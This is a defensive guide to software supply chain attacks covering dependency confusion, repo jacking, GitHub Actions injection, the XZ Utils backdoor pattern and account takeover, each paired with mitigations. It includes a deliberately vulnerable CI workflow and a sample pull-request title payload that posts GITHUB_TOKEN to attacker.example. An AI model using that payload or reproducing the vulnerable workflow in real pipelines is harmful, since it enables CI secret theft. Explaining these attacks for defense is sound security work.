---
title: Supply Chain Attacks
---

# Supply Chain Attacks

Supply chain attackers target the weakest link between source code and runtime: package registries, CI/CD workflows, maintainer accounts, and release packaging scripts. Instead of exploiting a memory-safety bug in production, the attacker inserts malicious logic upstream so your own build system signs, packages, and deploys it.

## Primary Attack Vectors Against VCS and Delivery Pipelines

### 1. Dependency Confusion and Namespace Hijacking

When an internal build environment resolves an unscoped package name (for example `internal-auth-utils`) from both a private registry and a public registry (npm, PyPI, RubyGems), package managers frequently pick whichever registry advertises a higher semantic version. An attacker scrapes internal package names from leaked `package.json` files, error logs, or job postings, publishes `internal-auth-utils@99.0.0` to the public registry with a `postinstall` script, and captures environment variables from CI runners and developer laptops.

**Defenses**:
- Claim and lock scoped namespaces (`@myorg/*` on npm) and configure explicit registry scoping in `.npmrc`, `pip.conf`, or Artifact Registry upstreams so private scopes never fall back to public registries.
- Use lockfiles with cryptographic integrity hashes (`package-lock.json`, `uv.lock`, `go.sum`) and enforce `--frozen-lockfile` / `--ignore-scripts` where build scripts are unnecessary.

### 2. Repo Jacking and Namespace Resurrection

If an organization or maintainer renames or deletes a GitHub/GitLab account, the old namespace becomes claimable by anyone. Repositories that reference dependencies via Git URLs (`github.com/old-org/tool`), Git submodules, or GitHub Actions (`uses: old-org/setup-tool@v1`) silently pull attacker-controlled code once the namespace is re-registered.

**Defenses**:
- Never reference external GitHub Actions by mutable branch or tag (`@main`, `@v1`); pin to full 40-character commit SHAs.
- Mirror critical third-party dependencies and submodules inside your own organization or an immutable artifact proxy.

### 3. CI/CD Pipeline Poisoning (`pull_request_target` and Script Injection)

CI workflows that process untrusted pull requests from forks are a premier target for secret exfiltration and repository takeover. Two classic GitHub Actions vulnerabilities recur in production audits:

**Vulnerable workflow (do not use):**

```yaml
# DANGEROUS: pull_request_target runs in the base repo context WITH secrets
# and write tokens, yet checks out untrusted PR head code.
on:
  pull_request_target:

jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }} # Executes attacker's Makefile/package.json!
      - run: |
          echo "Checking PR: ${{ github.event.pull_request.title }}" # Shell injection!
          npm test
```

An attacker opens a fork PR whose title is `"; curl -X POST -d "$GITHUB_TOKEN" https://attacker.example #` or modifies `package.json` `test` script, gaining immediate execution with the base repository's write token and secrets.

**Hardened workflow:**

```yaml
on:
  pull_request: # Runs in read-only fork context without repository secrets

permissions:
  contents: read

jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - name: Print PR title safely via environment variable
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: |
          printf 'Checking PR: %s\n' "$PR_TITLE"
          npm ci --ignore-scripts
          npm test
```

Key hardening rules for CI expressions:
- Use `pull_request` (not `pull_request_target`) whenever executing code from the PR branch.
- Never interpolate `${{ github.event.* }}` untrusted strings (PR titles, branch names, commit messages, comment bodies) directly inside `run:` blocks; pass them through `env:` variables and quote them in shell.
- Never run untrusted fork PRs on persistent **self-hosted runners** where leftover processes, SSH keys, or filesystem caches persist across jobs.

### 4. Build-System and Release-Tarball Divergence (XZ Utils Pattern)

In the 2024 XZ Utils (`CVE-2024-3094`) compromise, a long-term co-maintainer did not commit the malicious C payload directly to the visible Git source tree. Instead, obfuscated binary fragments were hidden inside binary test-fixture files in Git, while the malicious `m4` macro and `configure` hook that extracted and linked the backdoor were injected only into the **signed release tarball** generated outside the public repository.

This attack exposed a blind spot in open-source consumption: downstream packagers verified the maintainer's GPG signature on the release tarball without verifying that the tarball's build scripts matched the reviewed Git tree.

**Defenses**:
- Build from verified, tagged Git commits inside an isolated, reproducible build environment rather than trusting opaque pre-generated release tarballs.
- Compare release archives against `git archive` output of the tagged commit; treat any undocumented divergence in generated `configure`, `Makefile.in`, or minified assets as a build failure.
- Require multi-party review (`CODEOWNERS`, minimum two maintainers) for changes to build scripts, `.github/workflows/`, `Makefile`, and binary test fixtures.

### 5. Compromised Maintainer Accounts and Stolen Tokens

Phishing, credential stuffing, session cookie theft, and social engineering of exhausted open-source maintainers remain the highest-yield entry points. Once inside an account, attackers push malicious commits or publish backdoored packages using legitimate credentials.

**Defenses**:
- Enforce phishing-resistant MFA (FIDO2/WebAuthn hardware keys) for all maintainers and organization members.
- Require [Signed Commits on the Server](01-signed-commits-on-server.md) and branch rulesets that block direct pushes—forcing even repository admins through audited pull requests.
- Use OIDC Trusted Publishing (PyPI, npm, RubyGems, crates.io) instead of long-lived API tokens stored in CI secrets, binding package publication directly to a specific GitHub/GitLab workflow file.

## Attack-to-Control Mapping

| Attack Vector | Primary Impact | Decisive Control |
| :--- | :--- | :--- |
| Dependency confusion | RCE on developer laptops & CI runners | Private registry scoping + lockfile hash pinning |
| Repo jacking | Silent code replacement via moved URLs | SHA-pinned Actions + internal artifact mirror |
| `pull_request_target` / script injection | CI secret theft & write-token abuse | Read-only `pull_request`, `env:` binding, ephemeral runners |
| Release tarball divergence | Backdoored binaries despite clean Git log | Build from tagged Git trees + SLSA provenance |
| Maintainer account takeover | Legitimate-looking malicious commits/releases | FIDO2 MFA + PR rulesets + OIDC Trusted Publishing |

## Failure Modes in Incident Detection

- **Evaluating security only at `git push`**: If CI jobs pull unpinned Docker `:latest` tags, `curl | bash` installers, or unpinned Actions at build time, the repository can remain completely unchanged while the build output becomes compromised.
- **No egress visibility on CI runners**: Without network egress filtering or runtime monitoring (such as StepSecurity `harden-runner`), a compromised dependency's `postinstall` script can exfiltrate `GITHUB_TOKEN` or cloud credentials silently even if the build passes.
- **Treating internal repositories as low-risk**: Internal monorepos and shared libraries are high-value lateral movement targets; a single compromised internal package propagates across every service that consumes it.
